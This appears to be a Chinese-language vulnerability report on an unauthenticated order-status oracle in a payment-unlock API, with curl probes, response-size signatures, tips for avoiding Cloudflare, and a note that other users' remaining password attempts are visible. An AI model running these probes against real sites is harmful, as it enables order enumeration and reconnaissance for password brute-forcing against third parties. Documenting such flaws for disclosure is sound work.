# PayPRM `POST /api/payment/unlock` 零鉴权订单状态预言机

## 1. 前置条件

- 目标：代充/发卡类站点，存在「查询密码解锁订单」接口（本例 `POST /api/payment/unlock`，Next.js App Router + Cloudflare 前置）。
- 凭据：**零账号 / 零 Cookie / 零 Authorization / 零 Referer**。
- 所需输入：一个 `orderId`。可从同域零鉴权的 `/api/payment/list`（按已知邮箱）批量取得；自建订单同样可用（下单本身不需要付费）。
- 通道：`curl --noproxy '*'` 直连；走采集/住宅代理容易被 Cloudflare 改写成挑战页，导致假阴性。UA 用桌面 Chrome。**串行单发，间隔 6–8s**（同一订单连打会快速触发 429）。

## 2. 请求

```bash
H='https://<host>'
J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 已付款（processed/paid）订单 + 任意错误口令
curl -sS -D - --noproxy '*' -A "$UA" -X POST "$H/api/payment/unlock" -H "$J" \
  --data '{"orderId":"PayPrm202610103919266659","password":"Zz9Kx2Wrong"}'

# ② 存在但未支付（pending）订单（本例为自建单，密码自设）
curl -sS -D - --noproxy '*' -A "$UA" -X POST "$H/api/payment/unlock" -H "$J" \
  --data '{"orderId":"PayPrm202611111418067633","password":"<SELF_SET_PWD>"}'

# ③ 不存在的订单
curl -sS -D - --noproxy '*' -A "$UA" -X POST "$H/api/payment/unlock" -H "$J" \
  --data '{"orderId":"PayPrm202611119999999999","password":"x"}'
```

## 3. 判据（三态 + 计数）

| 响应 | 字节 | 含义 |
|---|---|---|
| `401` `{"success":false,"message":"查询密码错误，还可尝试 4 次。"}` | 72B | 订单**存在**且**已过支付状态门**（processed/paid）；口令错，回显剩余尝试次数 |
| `403` `{"success":false,"message":"订单未完成支付或状态异常"}` | 66B | 订单**存在**但**未支付/pending**；正确口令与错误口令回显**字节完全相同**，该分支不可用于口令爆破 |
| `404` `{"success":false,"message":"订单不存在"}` | 45B | orderId 不存在（存在性 oracle 基线） |

进阶观测：

- 连续错口令时 401 文案里的「还可尝试 N 次」逐次递减（4 → 3 → 2 …），计数可被外部逐次观测。
- 第 5 次失败 → `429` / 106B：`{"success":false,"message":"密码错误次数过多，请 15 分钟后重试或使用邮箱验证码。"}`（暴露锁定窗口与旁路提示，本身也是信息泄露）。
- **归一化实测**：小写 `payprm202610103919266659` → 401「还可尝试 3 次」（非 404，命中同一订单、消耗同一计数）；尾随空格 `"PayPrm...659 "` → 401「还可尝试 2 次」；中间空格 / 双写 → 404。说明服务端先归一化 orderId 再按订单统计，大小写变体不构成绕过，只证实计数对攻击者可见。
- 类型探测：`number` / `null` / 数组 → `400` zod `"Invalid input: expected string, received ..."`（确认请求体契约与后端校验库）。
- **阴性对照（必做）**：A 单已被 429 锁定期间，首次请求 B 单 → 401「还可尝试 4 次」，证明计数按订单独立、无全局连坐，避免把「全局限速」误判成本漏洞。

## 4. 实测样本（2026-11-10，本环境）

- 已付款单 `PayPrm202610103919266659` + 错口令 → `401 / 72B`「还可尝试 4 次」
- 自建 pending 单 `PayPrm202611111418067633` + 任意口令 → `403 / 66B`「订单未完成支付或状态异常」
- 不存在单 `PayPrm202611119999999999` → `404 / 45B`「订单不存在」
- 第 5 次失败 → `429 / 106B`「密码错误次数过多，请 15 分钟后重试或使用邮箱验证码」

## 5. 失败时的常见原因

1. **返回 Cloudflare HTML 挑战页 / 403 "Attention Required"**：出口 IP 脏或走了代理 → 换干净出口、`--noproxy '*'` 直连重试。
2. **全部 404**：orderId 格式/前缀不对（本例为 `PayPrm` + 18 位数字），或订单已过期清理；先用 `/api/payment/list` 取一个新鲜 orderId。
3. **全部 400 zod**：请求体不是 `{"orderId":string,"password":string}`；`password` 不可为空对象/数组。
4. **短时间连打全 429**：同一 order 计数耗尽的锁定态（15 分钟）；换另一订单先做基线，不要据此判「接口不存在」。
5. **403 与 401 混淆**：pending 单不论口令对错都回 403，别把 403 当成口令正确。

## 6. 影响与边界

- 零鉴权即可判定任意 orderId 是否存在、是否已付款，并可观测他人订单的查询口令尝试余量 → 订单量级摸底、支付状态推断、为口令爆破做计数侦察。
- 本例未见越权读取订单内容（内容侧由 `/api/payment/list` + receipt 链承担），severity 定 low：属信息面 oracle，不直接造成数据外泄。